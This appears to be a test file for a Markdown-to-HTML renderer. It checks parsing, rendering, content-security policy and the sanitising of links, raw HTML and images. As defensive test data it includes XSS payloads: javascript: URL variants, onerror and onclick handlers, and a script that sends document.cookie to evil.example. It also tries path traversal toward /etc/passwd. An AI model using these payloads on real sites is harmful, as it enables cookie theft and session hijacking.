const { test } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const ts = require('typescript');

// Transpiles src/markdown/*.ts on the fly; relative imports are followed, packages come from node_modules.
const modules = new Map();
function load(file) {
  file = path.resolve(__dirname, '../src/markdown', file);
  if (modules.has(file)) return modules.get(file).exports;
  const module = { exports: {} };
  modules.set(file, module);
  const compiled = ts.transpileModule(fs.readFileSync(file, 'utf8'), {
    compilerOptions: { module: ts.ModuleKind.CommonJS, target: ts.ScriptTarget.ES2022 },
  }).outputText;
  new Function('require', 'module', 'exports', compiled)(
    name => (name.startsWith('.') ? load(path.resolve(path.dirname(file), `${name}.ts`)) : require(name)),
    module, module.exports,
  );
  return module.exports;
}

const { parseMarkdown, safeLinkHref, safeDataImage, imageKey, fileBaseName, listImages, plainText, decodeEntities, cleanText } = load('markdownModel.ts');
const { buildHtmlDocument, renderBody, contentSecurityPolicy, escapeHtml } = load('markdownHtml.ts');
const { DEFAULT_OPTIONS, normalizeOptions } = load('markdownOptions.ts');
const { SAMPLE_MARKDOWN } = load('sample.ts');

const lines = (...parts) => parts.join('\n');
const PNG = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==';
const text = (value, marks = {}) => ({ type: 'text', text: value, ...marks });

test('inline formatting becomes text runs with marks, and line breaks are told apart', () => {
  const { blocks, title } = parseMarkdown(lines('# Report **Q3**', '', 'Plain *it* **bo** ***both*** ~~gone~~ `x < y` soft', 'wrap  ', 'hard'));
  assert.equal(title, 'Report Q3');
  assert.deepEqual(blocks[0], { type: 'heading', level: 1, id: 'report-q3', inlines: [text('Report '), text('Q3', { bold: true })] });
  assert.deepEqual(blocks[1].inlines, [
    text('Plain '), text('it', { italic: true }), text(' '), text('bo', { bold: true }), text(' '), text('both', { italic: true, bold: true }),
    text(' '), text('gone', { strike: true }), text(' '), text('x < y', { code: true }),
    // A single newline is a space; two trailing spaces make a real line break.
    text(' soft wrap'), { type: 'break' }, text('hard'),
  ]);
});

test('nested lists keep their kind, start number, tightness and task state', () => {
  const { blocks } = parseMarkdown(lines(
    '- alpha', '  1. one', '  2. two', '     - deep', '- beta', '',
    '3. three', '4. four', '',
    '- [x] done', '- [ ] todo', '',
    // A different bullet character starts a new list rather than continuing the task list.
    '* loose a', '', '* loose b', '', '  second paragraph',
  ));
  const [bullets, numbered, tasks, loose] = blocks;
  assert.equal(bullets.type, 'list');
  assert.equal(bullets.ordered, false);
  assert.equal(bullets.tight, true);
  assert.deepEqual(bullets.items.map(item => item.checked), [null, null]);
  assert.deepEqual(bullets.items[0].blocks[0], { type: 'paragraph', inlines: [text('alpha')] });
  const inner = bullets.items[0].blocks[1];
  assert.equal(inner.type, 'list');
  assert.equal(inner.ordered, true);
  assert.equal(inner.start, 1);
  assert.equal(inner.items.length, 2);
  const deep = inner.items[1].blocks[1];
  assert.equal(deep.ordered, false);
  assert.equal(plainText(deep.items[0].blocks[0].inlines), 'deep');

  assert.equal(numbered.ordered, true);
  assert.equal(numbered.start, 3, 'a list that starts at 3 keeps its first number');
  assert.deepEqual(tasks.items.map(item => item.checked), [true, false]);
  assert.equal(plainText(tasks.items[0].blocks[0].inlines), 'done', 'the [x] marker is not part of the text');
  assert.equal(loose.tight, false);
  assert.deepEqual(loose.items[1].blocks.map(block => block.type), ['paragraph', 'paragraph']);
});

test('tables carry a header row, column alignment and one cell per column', () => {
  const { blocks } = parseMarkdown(lines('| Name | Qty | Price | Note |', '|:-----|:---:|------:|------|', '| **Tea** | 2 | 3.50 | [site](https://example.com) |', '| Milk | 1 |'));
  const table = blocks[0];
  assert.equal(table.type, 'table');
  assert.deepEqual(table.align, ['left', 'center', 'right', null]);
  assert.deepEqual(table.header.map(plainText), ['Name', 'Qty', 'Price', 'Note']);
  assert.deepEqual(table.rows[0][0], [text('Tea', { bold: true })]);
  assert.equal(table.rows[0][3][0].type, 'link');
  assert.deepEqual(table.rows[1].map(plainText), ['Milk', '1', '', ''], 'a short row is padded to the header width');
});

test('code blocks keep their text exactly, including markup and blank lines', () => {
  const source = lines('<script>alert(1)</script>', '', '\tif (a < b && c > d) { return "x"; }', '# not a heading');
  const { blocks } = parseMarkdown(lines('```html', source, '```', '', '    indented code'));
  assert.deepEqual(blocks[0], { type: 'code', lang: 'html', text: source });
  assert.deepEqual(blocks[1], { type: 'code', lang: '', text: 'indented code' });
  const html = renderBody({ blocks, title: '' }, { mode: 'preview', remoteImages: false });
  assert.ok(html.includes('&lt;script&gt;alert(1)&lt;/script&gt;'));
  assert.ok(!html.includes('<script'));
});

test('links keep only safe absolute targets; anything else loses the link but keeps the words', () => {
  assert.equal(safeLinkHref('https://example.com/a b?x=1&y="2"'), 'https://example.com/a%20b?x=1&y=%222%22');
  assert.equal(safeLinkHref('HTTP://Example.com'), 'http://example.com/');
  assert.equal(safeLinkHref('mailto:ada@example.com'), 'mailto:ada@example.com');
  assert.equal(safeLinkHref('tel:+15551234'), 'tel:+15551234');
  assert.equal(safeLinkHref('#Top'), '#Top');
  const unsafe = [
    'javascript:alert(1)', 'JaVaScRiPt:alert(1)', '  javascript:alert(1)', 'java\tscript:alert(1)', 'java\nscript:alert(1)',
    '\u{1}javascript:alert(1)', 'javascript&colon;alert(1)', '&#106;avascript:alert(1)', '&#x6A;avascript:alert(1)',
    'data:text/html,<script>alert(1)</script>', 'data:text/html;base64,PHNjcmlwdD4=', 'vbscript:msgbox(1)', 'file:///etc/passwd',
    'blob:https://example.com/1', 'ftp://example.com/x', '//example.com/x', '/absolute/path', 'docs/setup.md', 'http://', 'https:', '#', '',
  ];
  for (const href of unsafe) assert.equal(safeLinkHref(href), null, JSON.stringify(href));

  const { blocks } = parseMarkdown(lines(
    '[good](https://example.com/x) [bad](javascript:alert(1)) [data](data:text/html;base64,PHNjcmlwdD4=) [rel](other.md) <https://auto.example> www.example.org',
  ));
  const inlines = blocks[0].inlines;
  assert.deepEqual(inlines.filter(item => item.type === 'link').map(item => item.href), ['https://example.com/x', 'https://auto.example/', 'http://www.example.org/']);
  assert.equal(plainText(inlines), 'good bad data rel https://auto.example www.example.org');
  assert.ok(!JSON.stringify(blocks).includes('javascript:'), 'the unsafe target is gone from the model, not just unlinked');
  assert.ok(!JSON.stringify(blocks).includes('data:text/html'));
});

test('a #fragment link points at a heading id or is dropped', () => {
  const { blocks } = parseMarkdown(lines('# Getting started', '', '## Getting started', '', '[one](#getting-started) [two](#Getting-Started-1) [none](#missing)'));
  assert.deepEqual(blocks.slice(0, 2).map(block => block.id), ['getting-started', 'getting-started-1']);
  const inlines = blocks[2].inlines;
  assert.deepEqual(inlines.filter(item => item.type === 'link').map(item => item.href), ['#getting-started', '#getting-started-1']);
  assert.equal(plainText(inlines), 'one two none');
});

test('raw HTML is neutralised: tags become literal text, comments vanish, <br> is a line break', () => {
  const { blocks } = parseMarkdown(lines(
    'Hello <span onclick="steal()">there</span> <img src=x onerror=alert(1)> a<br>b <!-- hidden -->c',
    '',
    '<div onmouseover="steal()">', '<script>fetch("https://evil.example/" + document.cookie)</script>', '</div>',
    '',
    '<!-- a comment block -->',
    '',
    '<iframe src="javascript:alert(1)"></iframe>',
  ));
  assert.deepEqual(blocks.map(block => block.type), ['paragraph', 'paragraph', 'paragraph']);
  assert.deepEqual(blocks[0].inlines, [
    text('Hello <span onclick="steal()">there</span> <img src=x onerror=alert(1)> a'), { type: 'break' }, text('b c'),
  ]);
  assert.equal(plainText(blocks[1].inlines), '<div onmouseover="steal()"> <script>fetch("https://evil.example/" + document.cookie)</script> </div>');

  // Every tag in the rendered page is one the renderer wrote itself.
  const body = renderBody({ blocks, title: '' }, { mode: 'file', remoteImages: true });
  assert.deepEqual([...new Set(body.match(/<[a-z][a-z0-9]*/gi))].sort(), ['<br', '<p']);
  assert.ok(body.includes('&lt;script&gt;fetch(&quot;https://evil.example/&quot; + document.cookie)&lt;/script&gt;'));
  assert.ok(body.includes('&lt;img src=x onerror=alert(1)&gt;'));
});

test('images are embedded data, an attached local file, a remote address, or nothing', () => {
  const images = new Map([[imageKey('Chart One.PNG'), PNG]]);
  const { blocks } = parseMarkdown(lines(
    `![dot](${PNG})`, '', '![chart](<./img/chart one.png>)', '', '![remote](https://example.com/a.png)', '', '![lost](missing.png)', '',
    '![js](javascript:alert(1))', '', '![html](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)', '', '[![linked](https://example.com/b.png)](https://example.com)',
  ), { images });
  const found = listImages({ blocks, title: '' });
  assert.deepEqual(found.map(image => [image.alt, image.kind]), [
    ['dot', 'embedded'], ['chart', 'embedded'], ['remote', 'remote'], ['lost', 'missing'], ['js', 'missing'], ['html', 'missing'], ['linked', 'remote'],
  ]);
  assert.equal(found[0].src, PNG);
  assert.equal(found[1].src, PNG, 'matched to the attached file by name, ignoring folder and case');
  assert.equal(found[2].src, 'https://example.com/a.png');
  assert.equal(found[3].src, 'missing.png');
  assert.equal(found[4].src, '');
  assert.equal(found[5].src, '');
  assert.equal(safeDataImage('data:image/svg+xml;base64,' + 'A'.repeat(40)), 'data:image/svg+xml;base64,' + 'A'.repeat(40));
  assert.equal(safeDataImage('data:image/svg+xml,<svg onload=alert(1)>'), null, 'only base64 image data is accepted');
  assert.equal(imageKey('C:\x5cdocs\x5cPhoto%20A.JPG?v=2'), 'photo a.jpg');
});

test('entities are decoded, characters XML forbids are removed, and Unicode survives', () => {
  assert.equal(decodeEntities('a &amp; b &lt;c&gt; &copy; &#8364; &#x1F600; &nosuch; &#0;'), 'a & b <c> © € 😀 &nosuch; \u{fffd}');
  assert.equal(cleanText('a\u{0}b\u{8}c\u{b}d\u{1f}e\tf\r\ng'), 'abcde\tf\ng');
  assert.equal(cleanText('ok 😀 \u{d83d} lone'), 'ok 😀  lone', 'a lone surrogate goes, a real pair stays');
  const { blocks, title } = parseMarkdown(lines('# Café 日本語 Ελληνικά 😀 مرحبا', '', 'Tom &amp; Jerry &copy; 2026 \u{1}x'));
  assert.equal(title, 'Café 日本語 Ελληνικά 😀 مرحبا');
  assert.equal(plainText(blocks[1].inlines), 'Tom & Jerry © 2026 x');
});

test('blockquotes, rules and deep nesting', () => {
  const { blocks } = parseMarkdown(lines('> quoted **text**', '>', '> - item', '', '---', '', '>'.repeat(40) + ' very deep'));
  assert.equal(blocks[0].type, 'quote');
  assert.deepEqual(blocks[0].blocks.map(block => block.type), ['paragraph', 'list']);
  assert.equal(blocks[1].type, 'rule');
  // Forty levels of quote don't recurse forever: past the limit the rest is kept as plain text.
  let depth = 0;
  for (let block = blocks[2]; block?.type === 'quote'; block = block.blocks[0]) depth++;
  assert.ok(depth > 10 && depth < 40, `nesting is capped (${depth})`);
  assert.ok(JSON.stringify(blocks[2]).includes('very deep'));
});

test('file names come from the first heading and are safe on every system', () => {
  assert.equal(fileBaseName(parseMarkdown('intro\n\n## Quarterly Report: Q3 / 2026!\n\n# Later').title), 'Quarterly-Report-Q3-2026');
  assert.equal(fileBaseName('年度報告 — 最終版'), '年度報告-最終版');
  assert.equal(fileBaseName('Café déjà vu'), 'Café-déjà-vu');
  assert.equal(fileBaseName('a/b:c*d?e"f<g>h|i'), 'a-b-c-d-e-f-g-h-i');
  assert.equal(fileBaseName('../../etc/passwd'), 'etc-passwd');
  assert.equal(fileBaseName('🚀 Launch plan'), 'Launch-plan');
  assert.equal(fileBaseName(''), 'document');
  assert.equal(fileBaseName('   ...   '), 'document');
  assert.equal(fileBaseName('CON'), 'document');
  assert.equal(fileBaseName('lpt1'), 'document');
  assert.equal(Array.from(fileBaseName('word '.repeat(60))).length <= 80, true);
  assert.ok(!fileBaseName('x'.repeat(79) + ' y z').endsWith('-'));
  assert.equal(fileBaseName(parseMarkdown('no heading here').title), 'document');
});

test('the HTML page forbids scripts, and links are inert in the preview', () => {
  assert.equal(contentSecurityPolicy(false), "default-src 'none'; img-src data:; style-src 'unsafe-inline'; base-uri 'none'; form-action 'none'");
  assert.equal(contentSecurityPolicy(true), "default-src 'none'; img-src data: https:; style-src 'unsafe-inline'; base-uri 'none'; form-action 'none'");
  const doc = parseMarkdown(lines('# Title & "quotes"', '', '[site](https://example.com/?a=1&b=2) [up](#title--quotes)', '', '![remote](https://example.com/a.png)', '', `![dot](${PNG})`, '', '![plain](http://example.com/insecure.png)'));
  const options = { ...DEFAULT_OPTIONS, author: 'Ada "L" <x>' };

  const preview = buildHtmlDocument(doc, options, { mode: 'preview', remoteImages: false });
  assert.ok(preview.startsWith('<!doctype html>'));
  assert.ok(preview.indexOf('Content-Security-Policy') < preview.indexOf('<style>'), 'the policy comes before anything it governs');
  assert.ok(preview.includes(`content="${escapeHtml(contentSecurityPolicy(false))}"`));
  assert.ok(preview.includes('<title>Title &amp; &quot;quotes&quot;</title>'));
  assert.ok(preview.includes('<meta name="author" content="Ada &quot;L&quot; &lt;x&gt;">'));
  assert.ok(!/href=/.test(preview), 'no link in the preview has an address to navigate to');
  assert.ok(preview.includes('<a title="https://example.com/?a=1&amp;b=2">site</a>'));
  assert.ok(!preview.includes('<img src="http'), 'remote images are not loaded unless asked for');
  assert.ok(preview.includes(`<img src="${PNG}" alt="dot">`));
  assert.ok(!/<script|javascript:|\son[a-z]+=/i.test(preview));

  const file = buildHtmlDocument(doc, options, { mode: 'file', remoteImages: true });
  assert.ok(file.includes('<a href="https://example.com/?a=1&amp;b=2" rel="noopener noreferrer">site</a>'));
  assert.ok(file.includes('<a href="#title--quotes">up</a>'));
  assert.ok(file.includes('<h1 id="title--quotes" class="doc-title">'), 'the only H1 is the document title');
  assert.ok(file.includes('<img src="https://example.com/a.png" alt="remote" referrerpolicy="no-referrer">'));
  assert.ok(!file.includes('<img src="http://'), 'only https images are ever loaded');
  assert.ok(file.includes('<a href="http://example.com/insecure.png" rel="noopener noreferrer">plain</a>'));

  const print = buildHtmlDocument(doc, options, { mode: 'print', remoteImages: false });
  assert.ok(print.includes('<a href="https://example.com/?a=1&amp;b=2"'), 'printed links stay clickable in the PDF');
  assert.ok(print.includes('<a href="#title--quotes">up</a>'), 'and a link to a heading becomes a jump inside the PDF');
});

test('the stylesheet carries the page set-up and the page-break rules', () => {
  const doc = parseMarkdown('# T');
  const a4 = buildHtmlDocument(doc, { ...DEFAULT_OPTIONS, style: 'plain' }, { mode: 'print', remoteImages: false });
  assert.ok(a4.includes('@page{size:A4;margin:1in}'));
  assert.ok(a4.includes('font:11pt/1.5 Arial'));
  const letter = buildHtmlDocument(doc, normalizeOptions({ style: 'plain', pageSize: 'letter', margins: 'narrow', font: 'serif', fontSize: 12 }), { mode: 'print', remoteImages: false });
  assert.ok(letter.includes('@page{size:letter;margin:0.5in}'));
  assert.ok(letter.includes('font:12pt/1.5 Georgia'));
  assert.ok(/h1,h2,h3,h4,h5,h6\{[^}]*break-after:avoid/.test(letter), 'headings stay with what follows');
  assert.ok(/tr\{break-inside:avoid/.test(letter), 'table rows are not split');
  assert.ok(/thead\{display:table-header-group\}/.test(letter), 'the header row repeats on each page');
  assert.ok(/pre\{[^}]*white-space:pre-wrap[^}]*orphans:3;widows:3/.test(letter), 'code breaks between lines, not leaving one behind');
  // Options from storage or a form are checked, not trusted.
  assert.deepEqual(normalizeOptions({ style: 'fancy', accent: 'red', pageSize: 'a3', font: 'comic', fontSize: 99, margins: 'none', toc: 'yes', pageNumbers: 1, title: ' x\u{0}y ', author: 7 }),
    { ...DEFAULT_OPTIONS, title: 'x y', author: '' });
  assert.equal(normalizeOptions({ accent: '#1a2b3c' }).accent, '1A2B3C');
});

test('lists and task items render as plain markup with a checkbox glyph', () => {
  const body = renderBody(parseMarkdown(lines('5. five', '   - [x] done', '   - [ ] todo')), { mode: 'file', remoteImages: false });
  assert.ok(body.includes('<ol class="d0 tight" start="5">'));
  assert.ok(body.includes('<ul class="d1 tight">'));
  assert.ok(body.includes('<li class="task done"><p><span class="box" role="img" aria-label="Done">☑</span>done</p></li>'));
  assert.ok(body.includes('aria-label="To do">☐</span>todo'));
  assert.ok(!/<input/.test(body));
});

test('the sample document parses into every kind of block', () => {
  const doc = parseMarkdown(SAMPLE_MARKDOWN);
  assert.equal(doc.title, 'Launch readiness report');
  const kinds = new Set(doc.blocks.map(block => block.type));
  for (const kind of ['heading', 'paragraph', 'quote', 'list', 'table', 'code', 'rule']) assert.ok(kinds.has(kind), kind);
  assert.deepEqual(listImages(doc).map(image => image.kind), ['embedded']);
  assert.ok(JSON.stringify(doc).includes('#summary'), 'the in-document link resolves');
});
